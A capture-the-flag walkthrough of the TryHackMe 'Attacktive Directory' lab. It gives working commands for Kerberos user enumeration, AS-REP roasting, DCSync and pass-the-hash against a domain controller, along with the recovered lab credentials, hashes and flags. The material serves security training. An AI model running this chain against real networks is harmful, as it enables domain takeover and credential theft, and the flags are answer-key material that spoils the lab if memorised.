# Attacktive Directory (Walkthrough)

Author: xG//05t  
Date: 18 June 2026

> This walkthrough was written for educational purposes. It documents work performed against a TryHackMe lab environment built for training and authorized practice. Do not apply these techniques against any system you do not own or lack explicit written authorization to test. Unauthorized access to computer systems is illegal.

## Target

| Field | Value |
|-------|-------|
| Box | Attacktive Directory (TryHackMe) |
| IP | 10.67.150.224 |
| Domain | spookysec.local |
| NetBIOS domain | THM-AD |
| Host | AttacktiveDirectory (ATTACKTIVEDIREC) |
| OS | Windows Server 2019, Build 17763 |
| Role | Domain Controller |

Attack Chain: 

```
+-------+
| recon |
+-------+
    |
    +--> +-------------------+
         | Kerberos userenum |
         +-------------------+
             |
             +--> +--------------+
                  | AS-REP roast |
                  +--------------+
                      |
                      +--> +------------+
                           | share read |
                           +------------+
                               |
                               +--> +--------+
                                    | DCSync |
                                    +--------+
                                        |
                                        +--> +---------------+
                                             | pass-the-hash |
                                             +---------------+
```
## 1. Recon

Used rustscan to sweep all ports fast, then pipe the open ones into nmap for service detection and default scripts. The `--ulimit 5000` raises the open file descriptor limit so rustscan can run a wide batch without throttling. Everything after `--` is passed straight to nmap.

```
rustscan -a 10.67.150.224 --ulimit 5000 -- -n -Pn -sV -sC -oN attacktive.nmap
```

Key findings:

- DNS (53), Kerberos (88), LDAP (389/3268), SMB (139/445), and Global Catalog confirm a Domain Controller.
- LDAP reported the domain as spookysec.local.
- RDP cert and NTLM info gave the host as AttacktiveDirectory.spookysec.local, NetBIOS domain THM-AD.
- WinRM (5985) open. This becomes the shell vector at the end of the chain.
- `smb2-security-mode` reported message signing enabled and required. SMB relay is off the table for this box.

## 2. SMB Enumeration

Ran enum4linux-ng against the null session.

```
enum4linux-ng -A 10.67.150.224
```

Result: the null session authenticated (empty username and password accepted) but every RPC enumeration call returned STATUS_ACCESS_DENIED. No users, no groups, no shares, no policy.

What did come back:

- Domain SID: S-1-5-21-3591857110-2884097990-301047963
- Domain facts confirmed: THM-AD, spookysec.local, ATTACKTIVEDIREC, Build 17763.

SAMR and RPC enumeration over SMB was a dead end. User discovery had to come from Kerberos instead.

## 3. Kerberos User Enumeration

The KDC returns a different error for a valid principal than for an unknown one. kerbrute abuses this on port 88 to confirm valid usernames with no credentials and no SMB session.

```
kerbrute userenum -d spookysec.local --dc 10.67.150.224 userlist.txt
```

kerbrute reported 16 valid hits, but Windows usernames are case insensitive, so the case variants collapse to 8 unique accounts:

```
james
svc-admin
robin
darkstar
administrator
backup
paradox
ori
```

`svc-admin` stood out by naming convention as a service account and became the priority target.

## 4. AS-REP Roasting

Checked the full user list for accounts with Kerberos pre-authentication disabled (UF_DONT_REQUIRE_PREAUTH). Those accounts return a crackable AS-REP blob without any credentials.

```
impacket-GetNPUsers spookysec.local/ -usersfile users.lst -no-pass -dc-ip 10.67.150.224 -format hashcat -outputfile asrep.hash
```

Only svc-admin had pre-auth disabled. Every other account returned "doesn't have UF_DONT_REQUIRE_PREAUTH set". Captured hash:

```
$krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:a76ee94c5bc5820cb48a9a192f1f5f21$e1e3243c...c1bc66
```

The `$23$` marks etype 23 (RC4-HMAC), which maps to hashcat mode 18200 (Kerberos 5, etype 23, AS-REP).

```
hashcat -a0 -m18200 asrep.hash passwordlist.txt
```

Cracked in under a second:

```
svc-admin:management2005
```

## 5. Authenticated SMB and Share Read

Validated the credential and enumerated shares with authentication.

```
nxc smb 10.67.150.224 -u svc-admin -p management2005 --shares
```

Shares invisible to the null session now appeared. `backup` showed READ.

```
Share      Permissions   Remark
backup     READ
IPC$       READ          Remote IPC
NETLOGON   READ          Logon server share
SYSVOL     READ          Logon server share
```

Pulled the single file out of the backup share.

```
smbclient //10.67.150.224/backup -U 'svc-admin%management2005'
smb: \> get backup_credentials.txt
```

The file was base64.

```
cat backup_credentials.txt | base64 -d
backup@spookysec.local:backup2517860
```

Second credential recovered: `backup:backup2517860`.

## 6. DCSync

The backup account holds directory replication rights (DS-Replication-Get-Changes and Get-Changes-All). Those rights let an account impersonate a DC and request password data over the replication protocol. secretsdump uses the DRSUAPI method to pull NTDS.dit without touching disk.

```
impacket-secretsdump spookysec.local/backup:backup2517860@10.67.150.224 -just-dc
```

Full domain hash dump returned. The line that matters:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
```

Administrator NT hash: `0e0363213e37b94221497260b0bcb4fc`

Note: account `a-spooks` (RID 1601) carries the identical NT hash. Same hash means the named domain admin and the built-in Administrator share a password. Either account gives full control.

## 7. Pass-the-Hash and Flags

WinRM (5985) was open from the recon scan, so the Administrator hash passed straight into evil-winrm for an interactive shell. No password needed.

```
evil-winrm -i 10.67.150.224 -u administrator -H 0e0363213e37b94221497260b0bcb4fc
```

Landed in a PowerShell session as Administrator and read the flags from the user desktops.

```
type C:\Users\svc-admin\Desktop\*.txt
type C:\Users\backup\Desktop\*.txt
type C:\Users\Administrator\Desktop\*.txt
```

## Flags

| Account | Flag |
|---------|------|
| svc-admin | TryHackMe{K3rb3r0s_Pr3_4uth} |
| backup | TryHackMe{B4ckM3UpSc0tty!} |
| Administrator | TryHackMe{4ctiveD1rectoryM4st3r} |

## Credentials Recovered

| Account | Secret | Source |
|---------|--------|--------|
| svc-admin | management2005 | AS-REP roast, cracked offline |
| backup | backup2517860 | base64 file in backup share |
| Administrator | 0e0363213e37b94221497260b0bcb4fc (NT hash) | DCSync via backup |
| a-spooks | 0e0363213e37b94221497260b0bcb4fc (NT hash) | DCSync, password reuse with Administrator |

## Path Summary

1. Recon confirmed a DC with signing required and WinRM open.
2. SMB null session was locked down, so user discovery moved to Kerberos on 88.
3. kerbrute returned 8 valid accounts.
4. svc-admin had pre-auth disabled. AS-REP roast plus hashcat gave management2005.
5. svc-admin read the backup share, which held a base64 credential for the backup account.
6. backup held replication rights. DCSync dumped the full NTDS.dit including the Administrator hash.
7. Pass-the-hash into evil-winrm gave a SYSTEM-level shell and all three flags.

